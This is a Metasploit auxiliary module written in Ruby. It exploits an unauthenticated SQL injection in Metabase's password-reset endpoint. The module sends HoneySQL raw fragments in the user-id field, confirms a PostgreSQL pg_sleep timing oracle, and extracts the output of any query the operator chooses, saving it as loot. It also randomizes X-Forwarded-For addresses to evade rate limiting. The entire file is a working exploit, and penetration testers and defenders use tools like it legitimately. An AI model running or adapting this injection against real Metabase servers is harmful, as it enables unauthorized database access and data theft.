# frozen_string_literal: true

##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Exploit::SQLi
  include Msf::Auxiliary::Report
  prepend Msf::Exploit::Remote::AutoCheck

  class ProbeError < StandardError; end

  # Minimum safe releases from the vendor's August 6, 2026 security update.
  FIXED_RELEASES = { 58 => 24, 59 => 21, 60 => 17, 61 => 11, 62 => 9, 63 => 5 }.freeze

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Metabase Password Reset SQL Injection',
        'Description' => %q{
          This module exploits an unauthenticated SQL injection in the Metabase
          password-reset endpoint. A user-id object containing a HoneySQL raw
          fragment reaches the application-database user lookup. The module uses
          PostgreSQL time-based blind SQL injection to read a stable,
          single-column, single-row SQL query and saves its result as loot.

          Metabase OSS and Enterprise branches 58 through 63 are affected before
          x.58.24, x.59.21, x.60.17, x.61.11, x.62.9, and x.63.5, respectively.
          Extraction requires a PostgreSQL application database and sufficient
          access to the password-reset endpoint despite its request throttling.
          The SourceAddressHeader option supports deployments that obtain the
          client address from a trusted proxy header.
        },
        'Author' => [
          'Metabase', # Vulnerability disclosure
          'EQSTLab', # Public PoC and analysis
          'bwatters-r7' # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-72898'],
          ['GHSA', 'vwf4-m7j8-wcjf'],
          ['URL', 'https://www.metabase.com/blog/security-update-6-aug-2026'],
          ['URL', 'https://github.com/EQSTLab/CVE-2026-72898/tree/123392d97ffaf80e39a0d7c9aa0f5bb1601edc6d']
        ],
        'DisclosureDate' => '2026-08-06',
        'DefaultOptions' => { 'RPORT' => 3000 },
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'SideEffects' => [IOC_IN_LOGS],
          'Reliability' => [] # This auxiliary retrieves data without opening a session.
        }
      )
    )

    register_options([
      OptString.new('TARGETURI', [true, 'Base path to Metabase', '/']),
      OptString.new('SQL', [true, 'Stable PostgreSQL query returning one row and one column', 'SELECT current_database()'])
    ])
    register_advanced_options([
      OptString.new('SourceAddressHeader', [false, 'Client-address header trusted by Metabase; unset to omit', 'X-Forwarded-For']),
      OptInt.new('MaxRequests', [true, 'Maximum password-reset requests per check or extraction attempt', 4096])
    ])
  end

  def check
    @verified_sqli = nil
    return Exploit::CheckCode::Unsupported('SqliDelay must be greater than zero') unless datastore['SqliDelay'].positive?
    return Exploit::CheckCode::Unsupported('MaxRequests must be greater than zero') unless datastore['MaxRequests'].positive?

    version = metabase_version
    return Exploit::CheckCode::Unknown('Metabase session properties did not contain a recognizable version') unless version

    report_service(host: rhost, port: rport, proto: 'tcp', name: ssl ? 'https' : 'http', info: "Metabase #{version}")
    return Exploit::CheckCode::Safe("Metabase #{version} is outside the affected releases") unless affected_version?(version)

    if verify_sqli
      return Exploit::CheckCode::Vulnerable("Metabase #{version} executed PostgreSQL conditional sleep probes")
    end

    Exploit::CheckCode::Appears("Metabase #{version} is affected, but the PostgreSQL timing oracle was not confirmed")
  rescue Rex::ConnectionError, Rex::TimeoutError, ProbeError => e
    elog('Metabase SQL injection check failed', error: e)
    Exploit::CheckCode::Unknown(e.message)
  end

  def run
    fail_with(Failure::BadConfig, 'SqliDelay must be greater than zero') unless datastore['SqliDelay'].positive?
    fail_with(Failure::BadConfig, 'MaxRequests must be greater than zero') unless datastore['MaxRequests'].positive?
    unless (@verified_sqli == sqli_settings && @sqli) || verify_sqli
      fail_with(Failure::NotVulnerable, 'The PostgreSQL timing oracle could not be confirmed; check the application database and SourceAddressHeader')
    end

    report_service(host: rhost, port: rport, proto: 'tcp', name: ssl ? 'https' : 'http', info: 'Metabase')
    report_vuln(host: rhost, port: rport, proto: 'tcp', name: name, refs: references, info: 'PostgreSQL conditional sleep probes confirmed CVE-2026-72898')

    # The helper casts each result to bytea. convert_to preserves literal
    # backslashes instead of interpreting them as PostgreSQL bytea escapes.
    # COALESCE handles NULL, and the scalar subquery enforces the result shape.
    query = "SELECT convert_to(COALESCE((#{datastore['SQL']})::text, ''), 'UTF8')"
    # Metabase's authentication fallback swallows database exceptions and still
    # returns HTTP 400. Validate the scalar before entering the length detector,
    # which otherwise cannot distinguish an SQL error from a false predicate.
    predicate = "1=(CASE WHEN (#{query}) IS NOT NULL THEN (SELECT 1 FROM pg_sleep(#{datastore['SqliDelay']})) ELSE 1 END)"
    unless @sqli.blind_request(predicate)
      fail_with(Failure::UnexpectedReply, 'SQL did not produce a readable scalar; check the query and the timing oracle')
    end

    print_status('Extracting the SQL query result')
    result = @sqli.run_sql(query)
    fail_with(Failure::UnexpectedReply, 'SQL extraction returned no result') if result.nil?

    path = store_loot('metabase.sqli.query', 'text/plain', rhost, result, 'metabase_query.txt', 'Metabase SQL query result')
    # Escape terminal controls and Framework's percent-prefixed color markup.
    display_result = result.dump.gsub('%') { '\\x25' }
    print_good("Query result: #{display_result}")
    print_good("Query result saved to #{path}")
  rescue Rex::ConnectionError, Rex::TimeoutError => e
    elog('Metabase SQL extraction connection failed', error: e)
    fail_with(Failure::Unreachable, e.message)
  rescue ProbeError => e
    elog('Metabase SQL extraction failed', error: e)
    fail_with(Failure::UnexpectedReply, e.message)
  ensure
    @verified_sqli = nil
  end

  def metabase_version
    res = send_request_cgi('method' => 'GET', 'uri' => normalize_uri(target_uri.path, 'api', 'session', 'properties'))
    raise Rex::ConnectionError, 'Metabase session properties request received no response' unless res
    raise ProbeError, "Metabase session properties request returned HTTP #{res.code}" unless res.code == 200

    properties = res.get_json_document
    return nil unless properties.is_a?(Hash) && properties['version'].is_a?(Hash) && properties.key?('has-user-setup')

    tag = properties['version']['tag']
    return nil unless tag.is_a?(String) && tag.match?(/\Av[01]\.\d+\.\d+(?:\.\d+)*(?:-[0-9A-Za-z.-]+)?\z/)

    Rex::Version.new(tag.delete_prefix('v'))
  end

  def affected_version?(version)
    edition, branch = version.segments.first(2)
    patch = FIXED_RELEASES[branch]
    return false unless [0, 1].include?(edition) && patch

    version >= Rex::Version.new("#{edition}.#{branch}.0") && version < Rex::Version.new("#{edition}.#{branch}.#{patch}")
  end

  def sqli_settings
    [rhost, rport, ssl, target_uri.path, datastore['VHOST'], datastore['SourceAddressHeader'], datastore['SqliDelay'], datastore['HttpClientTimeout'], datastore['MaxRequests']]
  end

  def verify_sqli
    @verified_sqli = nil
    @sqli_requests = 0
    @sqli = create_sqli(dbms: PostgreSQLi::TimeBasedBlind) do |predicate|
      # Framework supplies a boolean expression. HoneySQL places our raw value
      # after "WHERE id =", which needs an integer scalar, not a boolean.
      inject_sql("(SELECT CASE WHEN #{predicate} THEN 1 ELSE 1 END)")
    end

    # Repeat the true/false pair so one slow request cannot establish the oracle.
    return false unless 2.times.all? { @sqli.test_vulnerable }

    @verified_sqli = sqli_settings
    true
  end

  def inject_sql(raw)
    # Bound both the helper's target-controlled length loop and its byte probes.
    if @sqli_requests >= datastore['MaxRequests']
      raise ProbeError, 'Reached MaxRequests while probing SQL; reduce the result size or increase MaxRequests'
    end

    @sqli_requests += 1
    headers = {}
    header = datastore['SourceAddressHeader']
    if header.present?
      # This only avoids per-client throttling when Metabase is actually
      # configured to trust this header (MB_SOURCE_ADDRESS_HEADER).
      headers[header] = Array.new(4) { rand(1..254) }.join('.')
    end
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'api', 'session', 'reset_password'),
      'ctype' => 'application/json',
      'headers' => headers,
      'data' => {
        'token' => "1_#{Rex::Text.rand_text_hex(32)}",
        'password' => "Aa1!#{Rex::Text.rand_text_alphanumeric(24)}",
        'user-id' => { 'raw' => raw }
      }.to_json
    )
    raise Rex::ConnectionError, 'Metabase password-reset SQL probe received no response; check HttpClientTimeout and SqliDelay' unless res

    document = res.get_json_document
    errors = document['errors'] if document.is_a?(Hash)
    password_error = errors['password'] if errors.is_a?(Hash)
    # Older handlers return HTTP 400 for throttle.core exceptions. Metabase's
    # own metabase.util.throttle/throttle-exception? identifies this same fixed,
    # nonlocalized exception prefix.
    if res.code == 429 || (password_error.is_a?(String) && password_error.start_with?('Too many attempts!'))
      raise ProbeError, 'Metabase throttled the password-reset endpoint; check SourceAddressHeader and the proxy configuration'
    end
    raise ProbeError, "Metabase password-reset SQL probe returned HTTP #{res.code}, expected HTTP 400" unless res.code == 400

    res
  end
end
